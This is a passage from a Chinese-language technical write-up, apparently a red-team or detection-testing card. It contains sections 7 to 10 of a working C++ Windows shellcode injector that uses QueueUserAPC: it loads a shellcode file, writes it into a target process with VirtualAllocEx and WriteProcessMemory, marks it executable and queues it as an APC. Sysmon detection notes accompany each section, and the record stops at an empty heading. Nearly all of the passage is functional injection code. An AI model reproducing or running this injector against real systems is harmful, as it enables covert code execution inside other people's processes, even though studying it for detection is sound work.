    // 扫描 argv 判断配置入口是否由命令行显式给出：显式 --config 优先于 CSKF_CONFIG
    bool cli_cfg = false;
    for (int i = 1; i < argc; ++i) { std::string a; if (to_utf8(argv[i], a) && a == "--config") cli_cfg = true; }
    std::string ev;
    if (!cli_cfg && read_env("CSKF_CONFIG", ev)) o.cfg = ev; // CLI 优先于环境变量
    // 显式配置（命令行或环境变量给出）缺失即报错；否则默认 ./cskf.json 允许不存在
    bool explicit_cfg = cli_cfg || !ev.empty();
    std::map<std::string, JVal> f; bool found = false; std::string err;
    // 第二层（最低文件层）：JSON；读取/解析失败直接记 config.load 错误并返回其退出码
    int rc = load_json(o.cfg, explicit_cfg, found, f, err);
    if (rc != 0) { emit_log("ERROR", "config.load", rc, "config load failed", err); return rc; }
    if (found) {
        // 本卡只识别 4 个字段；其余字段忽略并累计数量，只记一次计数告警，不输出字段名与值
        static const char* known[] = {"target_pid", "tid", "shellcode_file", "log_level"};
        for (const auto& kv : f)
            if (std::find(std::begin(known), std::end(known), kv.first.c_str()) == std::end(known)) ++unknown;
        // 非平凡 lambda：按字段类型校验并写回目标字段。num=true 要求 JSON 数字且能解析为 uint32，
        // 否则 num=false 要求字符串；字段缺失返回 0（保持当前值），类型不符记 config.load 并返回 3(E_VERIFY)。
        auto pick = [&](const char* key, std::string& dst, bool num) -> int {
            auto it = f.find(key); if (it == f.end()) return 0;
            uint32_t tmp = 0;
            if (it->second.k != (num ? JVal::Num : JVal::Str) || (num && !u32(it->second.t, tmp))) {
                emit_log("ERROR", "config.load", 3, "JSON field type mismatch",
                         std::string("E_VERIFY: JSON field ") + key + " type mismatch");
                return 3;
            }
            dst = it->second.t; return 0;               // 保存原始文本，数字合法性已由 u32 确认
        };
        // 依次覆盖 4 个字段；任一字段类型错误立即返回 3，不再处理后续字段
        if ((rc = pick("target_pid", o.pid, true)) || (rc = pick("tid", o.tid, true)) ||
            (rc = pick("shellcode_file", o.sh, false)) || (rc = pick("log_level", o.lvl, false))) return rc;
    }
    // 第三层：环境变量；数字型变量解析失败归 E_VERIFY(3)，覆盖 JSON 与宏默认值
    uint32_t chk = 0; // D02 第 3.2 节：环境变量数字解析失败归 E_VERIFY(3)
    if (read_env("CSKF_TARGET_PID", ev)) { o.pid = ev; if (!u32(ev, chk)) return fatal(3, "E_VERIFY", "CSKF_TARGET_PID is not uint32"); }
    if (read_env("CSKF_TID", ev)) { o.tid = ev; if (!u32(ev, chk)) return fatal(3, "E_VERIFY", "CSKF_TID is not uint32"); }
    if (read_env("CSKF_SHELLCODE_FILE", ev)) o.sh = ev;   // 路径与日志级别由 validate 统一校验
    if (read_env("CSKF_LOG_LEVEL", ev)) o.lvl = ev;
    return 0;
}

// validate：合并完成后做语义校验，拒绝越界/自指/非法枚举值，避免把无效参数带入 Win32 调用。
// 输入 o 为合并后的选项；合法返回 0，任一检查失败经 fatal 记日志并返回 1（E_ARG）。
// 本段不打开进程或线程，全部在本地完成。
int validate(const Opt& o) {
    uint32_t p = 0, t = 0;
    // PID 须为 uint32，且排除 0（系统空闲进程）、4（System）与本进程自身
    if (!u32(o.pid, p) || p == 0 || p == 4 || p == GetCurrentProcessId())
        return fatal(1, "E_ARG", "invalid target_pid: exclude 0, 4, self");
    // TID 须为 uint32，且排除 0 与当前线程；是否属于目标 PID 由 GetProcessIdOfThread 再校验
    if (!u32(o.tid, t) || t == 0 || t == GetCurrentThreadId())
        return fatal(1, "E_ARG", "invalid tid: exclude 0, self");
    // 桩路径与配置路径均须非空、≤260 字符且为合法 UTF-8（后续还要转宽字符）
    if (o.sh.empty() || o.sh.size() > kMaxPath || !valid_utf8(o.sh) ||
        o.cfg.empty() || o.cfg.size() > kMaxPath || !valid_utf8(o.cfg))
        return fatal(1, "E_ARG", "invalid path length or UTF-8");
    // 日志级别只接受 DEBUG/INFO/WARN/ERROR；非法值 level_of 返回 -1
    if (level_of(o.lvl) < 0) return fatal(1, "E_ARG", "invalid log_level enum");
    // 内存保护模式只接受两种：rw-then-rx（默认）与 rwx（基线对照）
    if (o.mode != "rw-then-rx" && o.mode != "rwx") return fatal(1, "E_ARG", "--mode must be rw-then-rx or rwx");
    return 0;
}
```
条件：见卡头前提；四层优先级 CLI > `CSKF_*` > JSON > 编译期宏；PID/TID 排除 0、4、当前进程与 0、当前线程，路径 ≤260 字符，`--mode` 仅 `rw-then-rx`/`rwx`，`log_level` 仅四个枚举值；环境变量数字非法退出 3（`E_VERIFY`），命令行与校验失败退出 1（`E_ARG`）。
检测/噪声：未知 JSON 字段忽略并仅记一次 `config.unknown` 计数告警，不打印字段值；本段不打开进程或线程。

### 8. 关键进程护栏、可告警性探测与远程页释放

本段是注入主流程用到的三组辅助函数：`critical_image`/`base_name` 从完整映像路径取基名并按小写比对 10 个系统关键进程拒绝名单，`amd64` 用 `IsWow64Process2` 取有效机器类型判断是否为 `0x8664`，`probe_alertability` 在 `--probe-alertable` 下只读采样 RIP 并判断是否靠近可告警等待 API 入口，`free_remote` 只在入队前失败分支释放远程页。输入为路径、进程/线程句柄、基址与主错误码；输出为布尔判定、日志或原主错误码（仅主错误码为 0 且释放失败时提升为 2）。

```cpp
// QueueUserAPC注入.cpp 第 8/10 段：关键进程护栏、可告警性探测与远程页释放

// critical_image：按映像基名判断是否属于禁止注入的系统关键进程，比较前统一转小写。
// 输入 base 为映像基名（UTF-8）；命中拒绝名单返回 true，否则 false。
// 仅按基名匹配，日志也只记基名，不记完整路径与参数。
bool critical_image(const std::string& base) {
    std::string low = base;
    // 逐字节转小写，保证 System/smss.exe 等大小写混写也能命中
    std::transform(low.begin(), low.end(), low.begin(), [](unsigned char c) { return (char)std::tolower(c); });
    // 10 个系统关键映像：System（PID 4）、smss、csrss、wininit、services、lsass、winlogon、svchost、fontdrvhost、sihost
    static const char* deny[] = {"system", "smss.exe", "csrss.exe", "wininit.exe", "services.exe",
                                 "lsass.exe", "winlogon.exe", "svchost.exe", "fontdrvhost.exe", "sihost.exe"};
    for (const char* d : deny) if (low == d) return true;
    return false;
}
// base_name：从 QueryFullProcessImageNameW 返回的完整路径中取最后一段文件名。
// 输入 full 为 UTF-16 完整映像路径；返回 UTF-8 基名；为空或无法转为合法 UTF-8 时返回 "<non-ascii>"，
// 保证日志只输出可打印基名且不泄露非 ASCII 路径细节。
std::string base_name(const std::wstring& full) {
    size_t pos = full.find_last_of(L"\\/");           // 同时兼容反斜杠与正斜杠分隔
    std::string ascii;
    // 取最后一个分隔符之后的部分转 UTF-8；失败或空串统一替换为占位文本
    if (!to_utf8(pos == std::wstring::npos ? full : full.substr(pos + 1), ascii) || ascii.empty()) return "<non-ascii>";
    return ascii;
}
// amd64：用 IsWow64Process2 判断句柄对应进程的有效机器类型是否为 AMD64(0x8664)。
// 输入 h 为进程句柄（需 PROCESS_QUERY_LIMITED_INFORMATION）；输出 pm 为进程机器类型、nm 为本机原生类型。
// API 失败返回 false（调用方按 GetLastError 归 E_PERM/E_INTERNAL）；成功时按有效类型比较并返回结果。
// 非 WOW64 时 pProcessMachine=UNKNOWN，有效架构由 pNativeMachine 给出。
bool amd64(HANDLE h, USHORT& pm, USHORT& nm) {
    if (!IsWow64Process2(h, &pm, &nm)) return false;
    // 有效机器类型：进程处于 WOW64 时取 pm，否则取 nm
    return (pm == IMAGE_FILE_MACHINE_UNKNOWN ? nm : pm) == IMAGE_FILE_MACHINE_AMD64;
}

// probe_alertability：--probe-alertable 开启时的只读弱启发式提示：采样目标线程当前 RIP，
// 判断是否落在常见可告警等待 API 入口 ±512 字节窗口内。输入 ht 为线程句柄（需 THREAD_GET_CONTEXT）；
// 无返回值。GetThreadContext 失败时记 WARN thread.probe 并返回，不中止主流程；
// 无论命中与否都明确标注「仅为提示，不能证明 bAlertable 为 TRUE 或 APC 会投递」。
void probe_alertability(HANDLE ht) {
    // 待比对 API 表：ntdll 的等待/测试入口、kernel32 的可告警等待封装、user32 的消息等待
    struct W { const wchar_t* dll; const char* fn; };
    static const W apis[] = {
        {L"ntdll.dll", "NtDelayExecution"}, {L"ntdll.dll", "NtWaitForSingleObject"},
        {L"ntdll.dll", "NtWaitForMultipleObjects"}, {L"ntdll.dll", "NtTestAlert"},
        {L"kernel32.dll", "SleepEx"}, {L"kernel32.dll", "WaitForSingleObjectEx"},
        {L"kernel32.dll", "WaitForMultipleObjectsEx"}, {L"kernel32.dll", "SignalObjectAndWait"},
        {L"user32.dll", "MsgWaitForMultipleObjectsEx"}
    };
    std::vector<uintptr_t> addrs;
    // 只收集已加载模块中能解析到的函数地址；模块未加载或导出不存在时跳过该表项
    for (const auto& a : apis) if (HMODULE m = GetModuleHandleW(a.dll))
        if (FARPROC p = GetProcAddress(m, a.fn)) addrs.push_back((uintptr_t)p);
    // CONTEXT_CONTROL 在 x64 下包含 Rip；只读取控制寄存器快照，不修改目标线程
    CONTEXT ctx{}; ctx.ContextFlags = CONTEXT_CONTROL; // x64 下包含 Rip；需 THREAD_GET_CONTEXT
    if (!GetThreadContext(ht, &ctx)) {
        // 目标线程正在运行或权限不足时可能取不到一致快照：记 WARN 并返回，不视为失败退出
        emit_log("WARN", "thread.probe", 0, "heuristic alertability probe failed (running thread snapshot unavailable)",
                 "E_INTERNAL: GetThreadContext failed (" + winerr(GetLastError()) + ")");
        return;
    }
    uintptr_t rip = (uintptr_t)ctx.Rip; bool near = false;
    // 计算 rip 与各 API 入口的绝对距离，≤0x200（±512 字节）即视为靠近；仅启发式，不证明告警标志
    for (uintptr_t a : addrs) if (((rip > a) ? rip - a : a - rip) <= 0x200) { near = true; break; } // ±512 B 窗口
    // 靠近记 INFO、不靠近记 WARN，msg 明确写出 near_wait_api 标志与「不能证明投递」的限定
    emit_log(near ? "INFO" : "WARN", "thread.probe", 0,
             "heuristic alertability probe: rip=" + hex(rip) + " near_wait_api=" + (near ? "1" : "0") +
             " (hint only; bAlertable and APC delivery not proven)");
}
// free_remote：入队前失败分支的远程页回收；成功入队后绝不调用（APC 尚未执行，释放会让目标取指崩溃）。
// 输入 hp 为进程句柄、base 为 VirtualAllocEx 返回的原基址、primary_rc 为主错误退出码；
// 返回 primary_rc（释放成功或目标已退出），仅当 primary_rc==0 且释放失败时为 2（E_INTERNAL）。
// MEM_RELEASE 要求 dwSize=0 且 lpAddress 为原分配基址。
int free_remote(HANDLE hp, LPVOID base, int primary_rc) {
    if (!base) return primary_rc;                       // 未分配过远程页，无需释放
    // 成功释放：记 INFO cleanup.freed，保留主错误码不变
    if (VirtualFreeEx(hp, base, 0, MEM_RELEASE)) {
        emit_log("INFO", "cleanup.freed", 0, "remote allocation released with MEM_RELEASE"); return primary_rc;
    }
    unsigned long e = GetLastError(); DWORD code = 0;
    // 区分「目标进程已退出导致释放失败」与「目标仍存活但页未释放」：前者仅告警，后者记 ERROR
    bool gone = GetExitCodeProcess(hp, &code) && code != STILL_ACTIVE;
    std::string err = "E_INTERNAL: VirtualFreeEx failed (" + winerr(e) + ")";
    if (gone) { emit_log("WARN", "cleanup.freed", 0, "release failed because target already exited", err); return primary_rc; }
    emit_log("ERROR", "cleanup.fail", 2, "remote allocation still present in live target", err);
    // 仅在原本没有主错误（primary_rc==0）时把退出码提升为 2，避免覆盖更具体的失败码
    return primary_rc == 0 ? 2 : primary_rc;
}
```
条件：见卡头前提；护栏按 `QueryFullProcessImageNameW` 返回的基名匹配拒绝名单（大小写不敏感）；`--probe-alertable` 另需 `THREAD_GET_CONTEXT` 与 `THREAD_QUERY_INFORMATION`；`free_remote` 只在入队前失败分支被调用，`MEM_RELEASE` 要求 `lpAddress` 为原基址且 `dwSize=0`。
检测/噪声：`--probe-alertable` 只读调用 `GetThreadContext` 采样 RIP（±512 B 窗口启发式）并记 `thread.probe`，不写线程上下文；`free_remote` 成功记 `cleanup.freed`，目标已退出记 `cleanup.freed` WARN，目标仍存活且释放失败记 `cleanup.fail`；不产生 Sysmon 8/7。

### 9. 注入主流程（打开进程到入队与状态判读）

本段是调用链主体 `run_inject`：依次执行 `OpenProcess(0x1028)`、映像基名护栏、`IsWow64Process2` 位数校验、`OpenThread`（按选项扩展权限）与 `GetProcessIdOfThread` 归属校验、`VirtualAllocEx`/`WriteProcessMemory`、`rw-then-rx` 下的 `VirtualProtectEx` 与 `FlushInstructionCache`、`QueueUserAPC`，最后按 `--wait-ms` 等待线程对象并判读。输入为已校验选项与桩字节，输出为退出码 0–4；`ERROR_ACCESS_DENIED` 统一归 4（`E_PERM`），`OpenThread` 的 `ERROR_INVALID_HANDLE` 归 1（`E_NOT_FOUND`），短写与 TID 归属不符归 3（`E_VERIFY`），其余 Win32 失败归 2（`E_INTERNAL`）；入队前失败释放远程页，入队成功则有意保留并记 `cleanup.keep`。

```cpp
// QueueUserAPC注入.cpp 第 9/10 段：注入主流程（打开进程、护栏、分配写入、入队与状态判读）

// run_inject：执行完整注入调用链。输入 o 为已校验的选项、payload 为桩文件字节；
// 返回 0（入队成功，含 --wait-ms 超时）或 1/2/3/4（失败退出码，对应 E_ARG/E_NOT_FOUND、E_INTERNAL、
// E_VERIFY、E_PERM）。失败分支在入队前释放远程页；成功入队后有意保留远程页并记 cleanup.keep。
// 进程/线程句柄均由 HandleCloser 托管，任一提前返回都会自动关闭；本函数不修改线程上下文、不创建远程线程。
int run_inject(const Opt& o, const std::vector<uint8_t>& payload) {
    uint32_t pid = 0, tid = 0; u32(o.pid, pid); u32(o.tid, tid); // validate 已确认可解析，这里转回数值
    // 1) OpenProcess：0x1000(QUERY_LIMITED_INFORMATION) | 0x8(VM_OPERATION) | 0x20(VM_WRITE)=0x1028。
    //    不请求 PROCESS_CREATE_THREAD(0x2)：本链不创建远程线程，是 Sysmon 10 判读的关键差异。
    HandleCloser hp(OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, pid));
    if (!hp) {
        // 打开失败按错误码分类：ACCESS_DENIED→4(E_PERM)，INVALID_PARAMETER(PID 0)→1(E_ARG)，其余→2(E_INTERNAL)
        unsigned long e = GetLastError();
        int rc = e == ERROR_ACCESS_DENIED ? 4 : (e == ERROR_INVALID_PARAMETER ? 1 : 2);
        emit_log("ERROR", "openprocess.fail", rc, "OpenProcess failed",
                 std::string(rc == 4 ? "E_PERM" : rc == 1 ? "E_ARG" : "E_INTERNAL") + ": OpenProcess (" + winerr(e) + ")");
        return rc;
    }
    emit_log("INFO", "openprocess.ok", 0, "target process opened with minimal access 0x1028");

    // 2) 护栏：查询映像并拒绝系统关键进程。
    //    32768 宽字符缓冲覆盖长路径；ilen 入参为缓冲容量，返回后为实际字符数（不含 NUL）。
    std::wstring img(32768, L'\0'); DWORD ilen = (DWORD)img.size();
    if (!QueryFullProcessImageNameW(hp.get(), 0, &img[0], &ilen)) {
        // 查询失败：ACCESS_DENIED→4，其余→2；不继续后续分配
        unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        emit_log("ERROR", "guard.critical", rc, "cannot verify target image name",
                 std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": QueryFullProcessImageNameW (" + winerr(e) + ")");
        return rc;
    }
    img.resize(ilen);
    // 只取基名做拒绝名单比对；命中即记 guard.critical 并退出 1(E_ARG)，此时尚未打开线程或分配内存
    std::string bname = base_name(img);
    if (critical_image(bname)) {
        emit_log("ERROR", "guard.critical", 1, "refused system critical process: " + bname, "E_ARG: critical process deny list");
        return 1;
    }

    // 3) 位数校验：注入端与目标有效机器类型都须为 AMD64(0x8664)。
    //    IsWow64Process2 失败按 ACCESS_DENIED→4、其余→2；成功但类型不符→3(E_VERIFY)，均在分配内存前退出。
    USHORT spm = 0, snm = 0, tpm = 0, tnm = 0;
    if (!amd64(GetCurrentProcess(), spm, snm) || !amd64(hp.get(), tpm, tnm)) {
        unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        emit_log("ERROR", "arch.fail", rc, "IsWow64Process2 failed",
                 std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": IsWow64Process2 (" + winerr(e) + ")");
        return rc;
    }
    // 计算有效机器类型：非 WOW64 时取原生类型；两端都必须是 AMD64 才允许继续
    USHORT se = spm == IMAGE_FILE_MACHINE_UNKNOWN ? snm : spm, te = tpm == IMAGE_FILE_MACHINE_UNKNOWN ? tnm : tpm;
    if (se != IMAGE_FILE_MACHINE_AMD64 || te != IMAGE_FILE_MACHINE_AMD64) {
        emit_log("ERROR", "arch.fail", 3, "architecture mismatch: self=" + hex(se) + " target=" + hex(te) + " (expected 0x8664)",
                 "E_VERIFY: x64-to-x64 only"); return 3;
    }
    emit_log("INFO", "arch.ok", 0, "architecture matched: self=" + hex(se) + " target=" + hex(te));

    // 4) OpenThread：最小 0x810 = THREAD_SET_CONTEXT(0x10) | THREAD_QUERY_LIMITED_INFORMATION(0x800)。
    //    QueueUserAPC 只要求 THREAD_SET_CONTEXT；其余位供归属校验、可选探测与等待。
    //    按选项追加权限：探测加 GET_CONTEXT(0x8)+QUERY_INFORMATION(0x40)，等待加 SYNCHRONIZE(0x100000)。
    DWORD ta = THREAD_SET_CONTEXT | THREAD_QUERY_LIMITED_INFORMATION;
    if (o.probe) ta |= THREAD_GET_CONTEXT | THREAD_QUERY_INFORMATION;
    if (o.wait_ms > 0) ta |= SYNCHRONIZE;
    HandleCloser ht(OpenThread(ta, FALSE, tid));
    if (!ht) {
        // 打开失败：ACCESS_DENIED→4(E_PERM)，INVALID_HANDLE（TID 不存在或已退出）→1(E_NOT_FOUND)，其余→2
        unsigned long e = GetLastError();
        int rc = e == ERROR_ACCESS_DENIED ? 4 : (e == ERROR_INVALID_HANDLE ? 1 : 2);
        emit_log("ERROR", "openthread.fail", rc, "OpenThread failed",
                 std::string(rc == 4 ? "E_PERM" : rc == 1 ? "E_NOT_FOUND" : "E_INTERNAL") + ": OpenThread (" + winerr(e) + ")");
        return rc;
    }
    emit_log("INFO", "openthread.ok", 0, "target thread opened: tid=" + std::to_string(tid) + " access=" + hex(ta));
    // 归属校验：TID 可能被其他进程复用，返回的 owner 为 0 或不等于目标 PID 即拒绝，避免排队到错误线程
    DWORD owner = GetProcessIdOfThread(ht.get()); // 防 TID 复用排错线程
    if (owner == 0 || owner != pid) {
        emit_log("ERROR", "thread.pid_mismatch", 3,
                 "thread owner pid=" + std::to_string(owner) + " != target pid=" + std::to_string(pid),
                 "E_VERIFY: TID does not belong to TARGET_PID"); return 3;
    }
    // 可选只读探测：只采样 RIP 并写 thread.probe 日志，不影响后续流程
    if (o.probe) probe_alertability(ht.get());

    // 5) 分配并写入。默认 rw-then-rx 先 PAGE_READWRITE(0x04)；rwx 一次给 RWX(0x40) 作对照。
    //    分配地址交给系统选择（lpAddress=nullptr），大小等于桩字节数，类型 MEM_COMMIT|MEM_RESERVE。
    bool rwx = (o.mode == "rwx");
    DWORD init = rwx ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
    LPVOID base = VirtualAllocEx(hp.get(), nullptr, payload.size(), MEM_COMMIT | MEM_RESERVE, init);
    if (!base) {
        // 分配失败：ACCESS_DENIED→4，其余（如 ACG 目标拒绝动态代码、内存不足）→2；尚未分配页故无需释放
        unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        emit_log("ERROR", "alloc.fail", rc, "VirtualAllocEx failed",
                 std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": VirtualAllocEx (" + winerr(e) + ")");
        return rc;
    }
    emit_log("INFO", "alloc.ok", 0, "remote memory allocated: base=" + hex((uintptr_t)base) +
             " protect=" + (rwx ? "PAGE_EXECUTE_READWRITE (0x40)" : "PAGE_READWRITE (0x04)") +
             " size=" + std::to_string(payload.size()));
    SIZE_T written = 0;
    // 写入桩字节；失败时按 ACCESS_DENIED→4、其余→2，并先释放已分配的远程页再返回
    if (!WriteProcessMemory(hp.get(), base, payload.data(), payload.size(), &written)) {
        unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        emit_log("ERROR", "write.fail", rc, "WriteProcessMemory failed",
                 std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": WriteProcessMemory (" + winerr(e) + ")",
                 (long long)written);
        return free_remote(hp.get(), base, rc);
    }
    // 短写：API 返回成功但实际写入少于桩大小，按 E_VERIFY(3) 处理并释放远程页
    if (written != payload.size()) {
        emit_log("ERROR", "write.fail", 3, "WriteProcessMemory short write", "E_VERIFY: written != payload size", (long long)written);
        return free_remote(hp.get(), base, 3);
    }
    emit_log("INFO", "write.ok", 0, "payload written to remote allocation", "", (long long)written);

    // 6) rw-then-rx：改 PAGE_EXECUTE_READ(0x20) 并取回旧保护；失败则释放页，不在 RW 页入队。
    //    oldp 输出旧保护（正常应为 0x04）；rwx 模式跳过本步并记 protect.skip。
    if (!rwx) {
        DWORD oldp = 0;
        if (!VirtualProtectEx(hp.get(), base, payload.size(), PAGE_EXECUTE_READ, &oldp)) {
            // 保护变更失败：ACCESS_DENIED→4、其余→2；页保持 RW 不可执行，释放后返回
            unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
            emit_log("ERROR", "protect.fail", rc, "VirtualProtectEx failed",
                     std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": VirtualProtectEx (" + winerr(e) + ")");
            return free_remote(hp.get(), base, rc);
        }
        emit_log("INFO", "protect.ok", 0, "remote protection changed: old=" + hex(oldp) + " new=0x20 (PAGE_EXECUTE_READ)");
    } else emit_log("INFO", "protect.skip", 0, "rwx mode: no VirtualProtectEx call");
    // 修改/生成代码后刷新目标指令缓存；失败仅告警，不中止入队。
    if (!FlushInstructionCache(hp.get(), base, payload.size()))
        emit_log("WARN", "flush.warn", 0, "FlushInstructionCache failed; continuing",
                 "E_INTERNAL: FlushInstructionCache failed (" + winerr(GetLastError()) + ")");
    else emit_log("INFO", "flush.ok", 0, "instruction cache flushed in target");

    // 7) 排队用户态 APC：pfnAPC=远程基址，dwData=远程基址（x64 下 rcx=dwData）。
    //    返回非 0 只表示入队；目标线程下次进入可告警等待时按 FIFO 投递。
    //    经 ULONG_PTR 中转，避免对象指针直接 reinterpret_cast 为函数指针的告警。
    ULONG_PTR routine = (ULONG_PTR)base;
    if (!QueueUserAPC((PAPCFUNC)routine, ht.get(), routine)) {
        // 入队失败：ACCESS_DENIED→4(E_PERM)，INVALID_HANDLE→1(E_NOT_FOUND)，其余（含 GEN_FAILURE(31) 线程正在终止）→2
        unsigned long e = GetLastError();
        int rc = e == ERROR_ACCESS_DENIED ? 4 : (e == ERROR_INVALID_HANDLE ? 1 : 2);
        emit_log("ERROR", "apc.queue_fail", rc, "QueueUserAPC failed",
                 std::string(rc == 4 ? "E_PERM" : rc == 1 ? "E_NOT_FOUND" : "E_INTERNAL") +
                 ": QueueUserAPC (" + winerr(e) + ")");
        return free_remote(hp.get(), base, rc);
    }
    // 成功入队后绝不能 VirtualFreeEx：APC 尚未执行，释放会让目标线程取指崩溃。
    // 有意保留远程页至测试进程终止，句柄由 HandleCloser 析构关闭。
    emit_log("INFO", "apc.queued", 0, "user APC queued: tid=" + std::to_string(tid) +
             " routine=" + hex(routine) + " dwData=" + hex(routine) + " (queued, not executed)");
    emit_log("WARN", "cleanup.keep", 0, "remote allocation intentionally retained until APC delivery; terminate test target to reclaim");

    // 8) 可选等待/状态判读：等待的是目标线程对象是否终止，不是 APC 完成事件；
    //    WAIT_TIMEOUT 在入队已成功的语义下不构成失败，程序仍退出 0。
    if (o.wait_ms > 0) {
        DWORD wr = WaitForSingleObject(ht.get(), o.wait_ms);
        if (wr == WAIT_OBJECT_0) {
            // 线程已终止：读取退出码，非 0 记 WARN、0 记 INFO；远程侧无法区分正常退出与 APC 崩溃
            DWORD code = 0;
            if (GetExitCodeThread(ht.get(), &code))
                emit_log(code != 0 ? "WARN" : "INFO", "thread.exited", 0,
                         "target thread exited after queue: code=" + hex(code) +
                         " (cannot distinguish normal exit from APC crash)");
            else emit_log("WARN", "thread.exited", 0, "thread signaled but GetExitCodeThread failed",
                          "E_INTERNAL: GetExitCodeThread failed (" + winerr(GetLastError()) + ")");
        } else if (wr == WAIT_TIMEOUT) {
            // 等待超时：线程仍存活，APC 可能尚未投递（目标未进入可告警等待），只记 WARN
            emit_log("WARN", "apc.wait_timeout", 0,
                     "target thread still alive after wait: APC may not have been delivered (check alertable wait state on target)");
        } else {
            // 其他等待失败（如句柄失效）：入队此前已成功，只记 WARN 不改变退出码
            emit_log("WARN", "apc.wait_failed", 0, "WaitForSingleObject failed; queue already succeeded",
                     "E_INTERNAL: WaitForSingleObject failed (" + winerr(GetLastError()) + ")");
        }
    }
    return 0; // E_OK
}
} // namespace
```
条件：见卡头前提；需目标存在同架构 x64 且会进入可告警等待的线程；进程句柄取 `0x1028`，线程句柄基础 `0x0810`，按 `--probe-alertable` 追加 `THREAD_GET_CONTEXT`/`THREAD_QUERY_INFORMATION`、按 `--wait-ms` 追加 `SYNCHRONIZE`；成功入队后有意保留远程页，不调用 `VirtualFreeEx`。
检测/噪声：一次调用产生 `OpenProcess`（Sysmon 10，`GrantedAccess=0x1028`）、`OpenThread`（`THREAD_SET_CONTEXT`）、`VirtualAllocEx`/`WriteProcessMemory` 与可选 `VirtualProtectEx`、`FlushInstructionCache`、`QueueUserAPC`；不产生 Sysmon 8（无远程线程）与 Sysmon 7（无模块加载）；日志依次为 `openprocess.ok`、`arch.ok`、`openthread.ok`、`alloc.ok`、`write.ok`、`protect.ok`/`protect.skip`、`flush.ok`/`flush.warn`、`apc.queued`、`cleanup.keep`（及可选 `thread.probe`/`thread.exited`/`apc.wait_timeout`/`apc.wait_failed`）。

### 10. wmain 入口、离线自检与顶层异常兜底

本段是进程入口 `wmain`：先把 `stderr` 固定为二进制换行，再调用四层配置合并、设置日志级别并记录配置与桩装载，按 `--selftest` 走离线自检分支，否则在 `try` 中调用 `run_inject`。输入为宽字符命令行，输出为退出码 0–4；`--help` 的哨兵 100 转为 0，配置/校验/桩读取错误直接返回其错误码，标准异常与未知异常都记 `fatal` 并返回 2（`E_INTERNAL`）。

```cpp
// QueueUserAPC注入.cpp 第 10/10 段：wmain 入口、离线自检与顶层异常兜底

// wmain：进程入口。输入 argc/argv 为宽字符命令行；返回 0–4 退出码（--help 返回 0）。
// 流程：固定 stderr 为二进制换行 → 四层合并 → 校验 → 读取桩文件 → 可选离线自检 → 注入主流程；
// 未捕获异常统一记 fatal 并返回 2(E_INTERNAL)。--selftest 不打开进程/线程。
int wmain(int argc, wchar_t** argv) {
    _setmode(_fileno(stderr), _O_BINARY); // JSON Lines 行尾严格为 \n，不做 \r\n 转换
    Opt o; int unknown = 0;
    // 四层配置合并；100 为 --help 哨兵，按 E_OK 退出 0；其他非 0 即错误码直接返回
    int rc = merge_config(argc, argv, o, unknown);
    if (rc == 100) return 0; // --help 已打印用法，按 E_OK 退出
    if (rc != 0) return rc;
    // 配置合并完成后才设置日志过滤级别，随后记录配置装载与合并结果（不打印配置原文）
    g_min_level = level_of(o.lvl);
    emit_log("INFO", "config.load", 0, "loading config");
    emit_log("INFO", "config.loaded", 0, "config loaded: pid=" + o.pid + " tid=" + o.tid +
             " mode=" + o.mode + " wait_ms=" + std::to_string(o.wait_ms) +
             " probe=" + (o.probe ? "1" : "0") + " log_level=" + o.lvl + " payload=" + o.sh);
    // 未知 JSON 字段只记一次计数告警，不输出字段名与值
    if (unknown > 0) emit_log("WARN", "config.unknown", 0, "ignored unknown JSON fields: count=" + std::to_string(unknown));
    // 语义校验；失败已由 validate 写 fatal 日志，直接以其退出码结束
    rc = validate(o); if (rc != 0) return rc;

    // 读取 <SHELLCODE_FILE>（1 B–16 MiB，仅只读）；失败记 payload.load 并返回对应退出码
    std::string raw, err;
    rc = read_file(o.sh, kMaxPayload, false, false, raw, err);
    if (rc != 0) { emit_log("ERROR", "payload.load", rc, "payload load failed", err); return rc; }
    std::vector<uint8_t> payload(raw.begin(), raw.end());
    emit_log("INFO", "payload.loaded", 0, "shellcode loaded: " + std::to_string(payload.size()) + " bytes",
             "", (long long)payload.size());
    // 离线自检分支：只写三条 selftest 日志并退出 0，不调用 OpenProcess/OpenThread/QueueUserAPC
    if (o.selftest) {
        emit_log("INFO", "selftest.begin", 0, "offline self-test: no process/thread access");
        emit_log("INFO", "selftest.log", 0, std::string("sample jsonl line for pid=") + o.pid + " tid=" + o.tid +
                 " payload_bytes=" + std::to_string(payload.size()));
        emit_log("INFO", "selftest.ok", 0, "offline self-test passed");
        return 0;
    }
    // 注入主流程包在 try 中：标准异常与未知异常都记 fatal 并返回 2，不让异常逃出 wmain
    try { return run_inject(o, payload); }
    catch (const std::exception& e) {
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL: exception"); return 2;
    } catch (...) {
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception", "E_INTERNAL: exception"); return 2;
    }
}
```
条件：见卡头前提；`--selftest` 只做配置合并、桩读取与日志自检，不调用 `OpenProcess`/`OpenThread`/`QueueUserAPC`；`stderr` 设为二进制模式，JSON Lines 行尾严格 `\n`。
检测/噪声：启动即向 `stderr` 写 `config.load`、`config.loaded`（及 `config.unknown`）与 `payload.loaded`；`--selftest` 写 `selftest.begin`/`selftest.log`/`selftest.ok` 后退出 0；未捕获异常记 `fatal` 退出 2；除只读桩文件外不产生目标侧行为。

## 预期行为与失败分支

